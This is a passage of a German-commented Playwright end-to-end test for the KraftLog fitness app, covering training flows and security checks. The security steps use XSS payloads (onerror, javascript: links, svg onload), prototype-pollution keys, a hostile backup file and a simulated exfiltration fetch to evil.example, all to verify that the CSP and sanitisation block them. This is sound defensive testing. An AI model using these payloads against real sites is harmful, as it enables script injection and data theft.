await step('Plan-Detail: Tag starten → Training, leeres Training verwerfen', async () => {
  await page.locator('.btn', { hasText: 'Starten' }).first().click();
  await expectHash(/^#\/training\/workout$/);
  await card(0).waitFor();
  const aw = await db((store) => store.getMeta('activeWorkout'));
  assert.equal(aw.planId, genPlanId, 'Training gehört nicht zum gestarteten Plan');
  const plan = await db((store, id) => store.get('plans', id), genPlanId);
  assert.equal(aw.planDayId, plan.days[0].id);
  assert.deepEqual(aw.exercises.map((e) => e.exerciseId), plan.days[0].exercises.map((e) => e.exerciseId));
  await page.locator('.tr-bar-finish').click();
  const dlg = dialog('Noch kein Satz abgehakt');
  await dlg.waitFor();
  await dlg.getByRole('button', { name: 'Verwerfen' }).click();
  await expectHash(/^#\/training$/);
  await toastWith('Training verworfen').waitFor();
  const st = await db((store) => ({ aw: store.getMeta('activeWorkout'), n: store.all('workouts').length }));
  assert.deepEqual(st, { aw: null, n: 1 });
  await page.locator('.tr-hero .tr-kicker-text', { hasText: 'Nächstes Training' }).waitFor();
  await shot('training-home-generator-plan');
});

// ---------------------------------------------------------------------------------------------------------------
// 8b. Sicherheit: CSP, Sicherungs-Prüfung, feindliche Sicherung
// ---------------------------------------------------------------------------------------------------------------
const CSP_EXPECTED = "default-src 'self'; script-src 'self'; connect-src 'self' https://api.anthropic.com; img-src 'self' data: blob:; style-src 'self' 'unsafe-inline'; font-src 'self'; object-src 'none'; base-uri 'self'; form-action 'none'; manifest-src 'self'; worker-src 'self'";

/** Elemente mit Inline-Handlern (on*-Attribute) oder injizierten Skripten/Bildern im ganzen Dokument. */
function injectedMarkup() {
  return page.evaluate(() => {
    const bad = [];
    for (const el of document.querySelectorAll('*')) {
      for (const a of el.attributes) {
        if (/^on/i.test(a.name)) bad.push(`${el.tagName}[${a.name}]`);
        if (/^(href|src|xlink:href)$/i.test(a.name) && /^\s*javascript:/i.test(a.value)) bad.push(`${el.tagName}[${a.name}=javascript:]`);
      }
      if (el.tagName === 'SCRIPT' && !el.src) bad.push('inline <script>');
      if (el.tagName === 'IMG' && el.getAttribute('src') === 'x') bad.push('<img src=x>');
    }
    return bad;
  });
}

await step('Sicherheit: CSP aktiv, Referrer aus, Sicherungsprüfung verlustfrei', async () => {
  const head = await page.evaluate(() => ({
    csp: document.querySelector('meta[http-equiv="Content-Security-Policy"]')?.content,
    cspFirst: document.head.querySelector('meta[http-equiv="Content-Security-Policy"]') === document.head.querySelectorAll('meta')[1],
    referrer: document.querySelector('meta[name="referrer"]')?.content,
    violations: window.__csp,
  }));
  assert.equal(head.csp, CSP_EXPECTED);
  assert.ok(head.cspFirst, 'CSP muss direkt nach <meta charset> stehen (vor allen Stylesheets/Skripten)');
  assert.equal(head.referrer, 'no-referrer');
  assert.deepEqual(head.violations, [], 'CSP-Verstöße im normalen Ablauf');
  // Alle externen Links: noopener + noreferrer; window.open ebenso (Quelltext-Prüfung, window.open ist gestubbt)
  for (const f of ['js/views/coach.js', 'js/views/profile.js']) {
    const src = fs.readFileSync(path.join(APP_DIR, f), 'utf8');
    for (const line of src.split('\n').filter((l) => /window\.open\(/.test(l))) assert.match(line, /'noopener,noreferrer'\)/, `${f}: ${line.trim()}`);
    for (const m of src.matchAll(/target: '_blank'[^}]*/g)) assert.match(m[0], /rel: 'noopener noreferrer'/, `${f}: ${m[0]}`);
  }
  // Export → Prüfung ergibt exakt dieselben Daten (nichts geht verloren) und ist idempotent; kein API-Schlüssel im Export.
  const r = await page.evaluate(async () => {
    const { store } = await import('/js/store.js');
    const { sanitizeBackup } = await import('/js/backup.js');
    const exp = JSON.parse(JSON.stringify(store.exportAll()));
    const a = sanitizeBackup(exp);
    const b = sanitizeBackup(JSON.parse(JSON.stringify(a)));
    return { exp, a, b, text: JSON.stringify(exp), key: store.settings().apiKey };
  });
  assert.ok(r.exp.meta.coachChat && r.exp.meta.coachChat.messages.length >= 4, 'Chat-Verlauf fehlt im Export');
  assert.deepEqual(r.a.collections, r.exp.collections, 'Prüfung verändert gültige Sammlungen');
  assert.deepEqual(r.a.meta, r.exp.meta, 'Prüfung verändert gültige Meta-Daten');
  assert.deepEqual(r.b, r.a, 'Prüfung ist nicht idempotent');
  assert.equal(r.key, API_KEY);
  assert.ok(!r.text.includes(API_KEY) && !r.text.includes('apiKey'), 'API-Schlüssel im Export');
});

await step('Sicherheit: h() erzeugt nie Markup oder Inline-Handler aus Daten', async () => {
  const r = await page.evaluate(async () => {
    const { h } = await import('/js/ui.js');
    window.__xss = undefined;
    // So sähe ein manipulierter „Name“ aus einer Sicherung aus, der an 2. Stelle von h() landet:
    const evil = { html: '<img src=x onerror="window.__xss=1">', onclick: 'window.__xss=2', onmouseover: 'window.__xss=3', href: 'javascript:window.__xss=4', srcdoc: '<script>1</script>', '<bad>': 1 };
    const span = h('span', evil);
    const a = h('a', { href: 'javascript:window.__xss=5', target: '_blank' }, 'x');
    const a2 = h('a', { href: 'https://claude.ai/new', target: '_blank' }, 'x');
    const img = h('img', { src: 'data:text/html,<script>1</script>' });
    document.body.append(span, a, img);
    span.click(); span.dispatchEvent(new MouseEvent('mouseover')); a.click();
    const out = {
      spanHtml: span.outerHTML, aHref: a.getAttribute('href'), aRel: a.getAttribute('rel'), a2Href: a2.getAttribute('href'),
      a2Rel: a2.getAttribute('rel'), imgSrc: img.getAttribute('src'), xss: window.__xss,
    };
    span.remove(); a.remove(); img.remove();
    return out;
  });
  assert.equal(r.xss, undefined);
  assert.doesNotMatch(r.spanHtml, /<img|onclick|onmouseover|javascript:|srcdoc/i, r.spanHtml);
  assert.equal(r.aHref, null);
  assert.equal(r.aRel, 'noopener noreferrer');
  assert.equal(r.a2Href, 'https://claude.ai/new');
  assert.equal(r.a2Rel, 'noopener noreferrer');
  assert.equal(r.imgSrc, null);
});

await step('Sicherheit: CSP blockiert eingeschleuste Inline-Handler und Datenabfluss', async () => {
  // Simuliert eine (hypothetische) Lücke, die doch Markup in den DOM bringt: Die CSP muss Skript und fetch() stoppen.
  const before = problems.length;
  const r = await page.evaluate(async () => {
    window.__xss = undefined;
    window.__csp = [];
    const d = document.createElement('div');
    d.innerHTML = '<img src="data:," onerror="window.__xss=\'csp\'"><a href="javascript:window.__xss=\'js\'">x</a>';
    document.body.appendChild(d);
    d.querySelector('a').click();
    let fetchBlocked = false;
    try { await fetch('https://evil.example/steal?k=1'); } catch { fetchBlocked = true; }
    await new Promise((res) => setTimeout(res, 300));
    d.remove();
    return { xss: window.__xss, fetchBlocked, violations: window.__csp };
  });
  await page.waitForTimeout(200);
  const added = problems.splice(before);
  assert.equal(r.xss, undefined, 'eingeschleuster Handler wurde ausgeführt');
  assert.ok(r.fetchBlocked, 'fetch zu fremdem Server nicht blockiert');
  assert.ok(r.violations.some((v) => /^script-src/.test(v)), 'kein script-src-Verstoß gemeldet: ' + r.violations);
  assert.ok(r.violations.some((v) => /^connect-src https:\/\/evil\.example/.test(v)), 'kein connect-src-Verstoß gemeldet: ' + r.violations);
  // Erwartete Browser-Meldungen dieser Probe entfernen – alles andere wäre ein echter Fehler.
  const unexpected = added.filter((p) => !/Content Security Policy|Failed to fetch|evil\.example/i.test(p));
  assert.deepEqual(unexpected, []);
});

await step('Sicherheit: kaputte Sicherung wird mit klarer Meldung abgelehnt – nichts ändert sich', async () => {
  const snapshot = () => db((store) => JSON.stringify({ c: ['workouts', 'plans', 'foodLog', 'foods', 'bodyweight', 'exercises'].map((c) => store.all(c).length), p: store.profile(), a: store.getMeta('activePlanId') }));
  const before = await snapshot();
  await tab('profile').click();
  await expectHash(/^#\/profile$/);
  const tryImport = async (name, text, re) => {
    const [chooser] = await Promise.all([page.waitForEvent('filechooser'), page.locator('.pr-import').click()]);
    await chooser.setFiles({ name, mimeType: 'application/json', buffer: Buffer.from(text) });
    const dlg = dialog('Import nicht möglich');
    await dlg.waitFor();
    assert.match(await dlg.locator('.pr-import-err-msg').textContent(), re);
    await dlg.getByRole('button', { name: 'OK' }).click();
    await expectNoOpenSheet();
  };
  // Datensatz ohne gültige ID / kein Objekt → ganze Datei abgelehnt (früher: halber Import möglich)
  await tryImport('kaputt1.json', JSON.stringify({ app: 'KraftLog', format: 1, collections: { workouts: [{ id: true }], plans: [] }, meta: {} }), /beschädigt \(Trainings, Eintrag 1\).*nicht verändert/);
  await tryImport('kaputt2.json', JSON.stringify({ app: 'KraftLog', format: 1, collections: { plans: [{ id: 'p1', name: 'X', days: 'kein Array' }] }, meta: {} }), /beschädigt \(Pläne, Eintrag 1\)/);
  await tryImport('kaputt3.json', JSON.stringify({ app: 'KraftLog', format: 1, collections: { foodLog: ['<script>alert(1)</script>'] } }), /beschädigt \(Ernährungstagebuch, Eintrag 1\)/);
  await tryImport('fremd.json', JSON.stringify({ app: 'Andere', collections: {} }), /keine KraftLog-Sicherung/);
  await tryImport('neu.json', JSON.stringify({ app: 'KraftLog', format: 2, collections: {} }), /neueren KraftLog-Version/);
  await tryImport('text.json', 'kein JSON <script>', /keine KraftLog-Sicherung/);
  // Zu viele Einträge direkt am Store
  const big = await db(async (store) => {
    try { await store.importAll({ app: 'KraftLog', collections: { plans: Array.from({ length: 2001 }, (_, i) => ({ id: 'p' + i, name: 'x', days: [] })) } }); return null; } catch (e) { return e.message; }
  });
  assert.match(big || '', /ungewöhnlich viele Einträge/);
  assert.equal(await snapshot(), before, 'abgelehnte Sicherung hat Daten verändert');
  assert.equal(await page.evaluate(() => window.__xss), undefined);
});

await step('Sicherheit: feindliche Sicherung wird entschärft (Skript-Namen, __proto__, falsche Typen)', async () => {
  const apiBefore = apiCalls.length;
  const now = Date.now();
  const today = todayKey();
  const X = (tag) => `<img src=x onerror="window.__xss='${tag}'">`;
  const hostile = {
    app: 'KraftLog', format: 1, exportedAt: new Date(now).toISOString(),
    __PROTO__: { polluted: 'top' },
    constructor: { prototype: { polluted: 'ctor' } },
    collections: {
      __PROTO__: { polluted: 'col' },
      evil: [{ id: 'x1', name: X('evilcol') }],
      plans: [{
        id: 'pl_evil', name: `${X('plan')}<script>window.__xss='script'</script>`, description: { html: X('desc') },
        __PROTO__: { polluted: 'row' }, source: 'claude', progression: ['x'], notes: '<b>fett?</b>',
        days: [{
          id: 'd1', name: { html: X('day'), onclick: "window.__xss='dayclick'" }, focus: ['<b>x</b>'],
          exercises: [
            { id: 'pe1', exerciseId: 'bankdruecken', sets: '999', repsMin: { x: 1 }, repsMax: -5, restSec: 1e9, note: { html: X('note') } },
            { id: 'pe2', exerciseId: { html: 'x' } },
            '<script>',
            { id: 'pe3', exerciseId: 'cx_evil', sets: 3, repsMin: 8, repsMax: 12, restSec: 90, note: "<svg onload=\"window.__xss='svg'\">" },
          ],
        }],
      }],
      workouts: [{
        id: 'wo_evil', name: { html: X('wo') }, notes: { html: X('notes') }, startedAt: now - 7200000, endedAt: now - 3600000,
        planId: 'pl_evil', planDayId: 'd1', extra: X('extra'),
        exercises: [{ id: 'we1', exerciseId: 'bankdruecken', note: X('wenote'), sets: [
          { id: 's1', weight: '80kg', reps: { a: 1 }, done: true, type: '<script>' },
          { id: 's2', weight: 80, reps: 8, done: true, type: 'normal', __PROTO__: { polluted: 'set' } },
        ] }],
      }],
      foodLog: [{ id: 'fl1', date: today, meal: '<script>', name: { html: X('food') }, amount: '100', unit: X('unit'), kcal: 'NaN', protein: -5, carbs: 1e12, fat: null }],
      foods: [{ id: 'cf_evil', name: "<script>window.__xss='foods'</script>", kcal: 'x', unit: '<b>', portions: [{ label: { html: 'x' }, amount: 50 }, 'junk'], category: '__proto__', custom: true }],
      bodyweight: [{ id: 'bw1', date: today, kg: 80.5 }],
      exercises: [{ id: 'cx_evil', name: X('ex'), muscle: '__proto__', secondary: ['constructor', 'brust'], equipment: { html: 'x' }, kind: 'evil', custom: true }],
    },
    meta: {
      __PROTO__: { polluted: 'meta' },
      evilKey: X('meta'),
      onboarded: true,
      activePlanId: 'pl_evil',
      profile: { name: { html: X('profile') }, sex: '<script>', birthYear: '1990', heightCm: 180, weightKg: 1e9, goal: 'constructor', limitations: ['x'] },
      settings: { apiKey: 'sk-ant-api03-ATTACKER-key', aiModel: '<script>', theme: '<img>', defaultRest: '90', sound: 'yes' },
      coachDraft: { handoff: { at: now, prompt: 'Hallo', url: "javascript:window.__xss='handoff'", copied: true }, pasted: { html: 'x' }, overrides: { __PROTO__: { id: 'x' }, '0.0': { id: '<script>' } } },
      coachChat: {
        id: 'chat_evil', system: 'sys', startedAt: now,
        messages: [
          { role: 'user', content: X('chatmsg') },
          { role: 'assistant', content: [
            { type: 'text', text: `**fett** ${X('md')} <script>window.__xss='md2'</script>` },
            { type: 'tool_use', id: 'tu1', name: 'propose_plan', input: { name: { html: X('tool') }, days: 'x', __PROTO__: { polluted: 'tool' } } },
          ] },
        ],
        adopted: { __PROTO__: 'x', tu1: 'pl_evil' },
        pending: null,
        error: { message: { html: X('chaterr') }, kind: 'x' },
      },
      nutritionTargets: { auto: false, kcal: '2000', protein: -1 },
    },
  };
  // JSON-Text mit echten "__proto__"-Schlüsseln (ein JS-Objektliteral würde stattdessen den Prototyp setzen)
  const text = JSON.stringify(hostile).replaceAll('"__PROTO__"', '"__proto__"');
  assert.ok(text.includes('"__proto__":{"polluted":"row"}'));

  await tab('profile').click();
  await expectHash(/^#\/profile$/);
  const [chooser] = await Promise.all([page.waitForEvent('filechooser'), page.locator('.pr-import').click()]);
  await chooser.setFiles({ name: 'KraftLog-Sicherung-Plan.json', mimeType: 'application/json', buffer: Buffer.from(text) });
  const dlg = dialog('Sicherung importieren?');
  await dlg.waitFor();
  const stats = await dlg.locator('.pr-import-stat').allTextContents();
  assert.deepEqual(stats.map((s) => s.replace(/\s+/g, ' ').trim()), ['1Trainings', '1Pläne', '1Mahlzeiten', '1Gewichte']);
  assert.doesNotMatch(await dlg.textContent(), /Profil:/, 'Profilname (Objekt) darf nicht angezeigt werden');
  await shot('hostile-import-confirm');
  await Promise.all([page.waitForEvent('load'), dlg.locator('.pr-import-confirm').click()]);
  await expectHash(/^#\/profile$/);

  // Gespeicherter Zustand: nur bereinigte Werte, nichts Fremdes, Schlüssel unverändert, kein Prototype Pollution
  const st = await db((store) => {
    const exp = store.exportAll();
    return {
      polluted: [({}).polluted, Object.prototype.polluted, [].polluted, Object.prototype.hasOwnProperty('polluted')],
      collections: Object.keys(exp.collections), metaKeys: Object.keys(exp.meta).sort(),
      plan: store.get('plans', 'pl_evil'), wo: store.get('workouts', 'wo_evil'), food: store.all('foodLog')[0],
      foods: store.all('foods')[0], ex: store.get('exercises', 'cx_evil'), profile: store.profile(), settings: store.settings(),
      draft: store.getMeta('coachDraft'), chat: store.getMeta('coachChat'), targets: store.getMeta('nutritionTargets'),
      active: store.getMeta('activePlanId'),
    };
  });
  assert.deepEqual(st.polluted, [undefined, undefined, undefined, false], 'Prototype Pollution');
  assert.deepEqual(st.collections, ['workouts', 'plans', 'foodLog', 'foods', 'bodyweight', 'exercises']);
  assert.deepEqual(st.metaKeys, ['activePlanId', 'coachChat', 'coachDraft', 'lastBackupAt', 'nutritionTargets', 'onboarded', 'profile', 'settings']);
  assert.equal(st.settings.apiKey, API_KEY, 'API-Schlüssel aus der Datei übernommen oder verloren');
  assert.deepEqual([st.settings.aiModel, st.settings.theme, st.settings.defaultRest, st.settings.sound], ['claude-opus-5-5', 'auto', 90, true]);
  assert.equal(st.plan.name, `${X('plan')}<script>window.__xss='script'</script>`, 'Text muss als Text erhalten bleiben');
  assert.ok(!('description' in st.plan) && !('progression' in st.plan) && !Object.keys(st.plan).includes('__proto__'), JSON.stringify(st.plan));
  assert.equal(st.plan.days[0].name, 'Tag 1');
  assert.ok(!('focus' in st.plan.days[0]));
  assert.deepEqual(st.plan.days[0].exercises.map((e) => [e.exerciseId, e.sets, e.repsMin, e.repsMax, e.restSec, e.note]),
    [['bankdruecken', 3, 8, 8, 600, ''], ['cx_evil', 3, 8, 12, 90, "<svg onload=\"window.__xss='svg'\">"]]);
  assert.equal(st.wo.name, 'Training');
  assert.ok(!('notes' in st.wo) && !('extra' in st.wo));
  assert.deepEqual(st.wo.exercises[0].sets.map((s) => [s.weight, s.reps, s.type]), [[0, 0, 'normal'], [80, 8, 'normal']]);
  assert.deepEqual([st.food.meal, st.food.name, st.food.amount, st.food.kcal, st.food.protein, st.food.carbs, st.food.fat],
    ['snack', 'Eintrag', 0, 0, 0, 10000, 0]);
  assert.equal(typeof st.food.unit, 'string');
  assert.deepEqual([st.foods.kcal, st.foods.unit, st.foods.category, st.foods.portions], [0, 'g', 'eigene', [{ label: 'Portion', amount: 50 }]]);
  assert.deepEqual([st.ex.muscle, st.ex.secondary, st.ex.equipment, st.ex.kind], ['bauch', ['brust'], 'koerpergewicht', 'compound']);
  assert.deepEqual(st.profile, { heightCm: 180 });
  assert.ok(st.draft.handoff && !('url' in st.draft.handoff), 'javascript:-Link übernommen');
  assert.deepEqual(st.draft.overrides, {});
  assert.ok(!('pasted' in st.draft));
  assert.equal(st.chat.error, null);
  assert.deepEqual(st.chat.adopted, { tu1: 'pl_evil' });
  assert.ok(!Object.keys(st.chat.messages[1].content[1].input).includes('__proto__'));
  assert.deepEqual(st.targets, { auto: false });
  assert.equal(st.active, 'pl_evil');

  // Alle betroffenen Ansichten rendern: nichts wird ausgeführt, Namen erscheinen als Text
  const routes = ['#/training', '#/plans', '#/plans/pl_evil', '#/training/history', '#/training/history/wo_evil',
    `#/nutrition?d=${today}`, '#/nutrition/foods', '#/stats', '#/stats/exercise/bankdruecken', '#/profile',
    '#/plans/coach/claude', '#/plans/coach/chat'];
  for (const r of routes) {
    await page.evaluate((h) => { location.hash = h; }, r);
    await page.waitForTimeout(350);
    assert.deepEqual(await injectedMarkup(), [], `eingeschleustes Markup auf ${r}`);
  }
  await page.evaluate((h) => { location.hash = h; }, '#/plans/pl_evil');
  await page.getByText(`${X('plan')}<script>`, { exact: false }).first().waitFor();
  await shot('hostile-plan-as-text');
  await page.evaluate((h) => { location.hash = h; }, '#/plans/coach/claude');
  const href = await page.locator('a.btn-ai', { hasText: 'Claude öffnen' }).getAttribute('href');
  assert.ok(href.startsWith('https://claude.ai/'), 'Claude-Link: ' + href);
  assert.equal(await page.locator('a.btn-ai', { hasText: 'Claude öffnen' }).getAttribute('rel'), 'noopener noreferrer');
  await page.evaluate((h) => { location.hash = h; }, '#/plans/coach/chat');
  await page.locator('.co-msg.user', { hasText: "onerror=\"window.__xss='chatmsg'\"" }).waitFor();
  await shot('hostile-chat-as-text');
  const fin = await page.evaluate(() => ({ xss: window.__xss, csp: window.__csp }));
  assert.equal(fin.xss, undefined, 'Skript aus der Sicherung wurde ausgeführt');
  assert.deepEqual(fin.csp, [], 'CSP-Verstöße beim Anzeigen der feindlichen Sicherung');
  assert.equal(apiCalls.length, apiBefore, 'unerwartete API-Anfrage durch die importierte Sicherung');
  assert.ok(apiCalls.every((c) => new URL(c.url).origin === 'https://api.anthropic.com'), 'API-Schlüssel an fremden Host');
});

// ---------------------------------------------------------------------------------------------------------------
// 9. Alle geladenen Dateien sind im Offline-Cache
// ---------------------------------------------------------------------------------------------------------------
await step('Alle geladenen Dateien stehen in sw.js ASSETS', async () => {
  const listed = new Set(ASSETS.map((a) => '/' + a.replace(/^\.\//, '')));
  const notCached = [...sameOriginPaths].filter((p) => !listed.has(p) && p !== '/sw.js');
  assert.deepEqual(notCached, [], 'Geladene Dateien fehlen in ASSETS');
});

await browser.close();
console.log(`\nE2E bestanden (${opt.dark ? 'dunkel' : 'hell'}) in ${((Date.now() - t0) / 1000).toFixed(1)} s · ${shotNo} Screenshots in ${OUT}`);
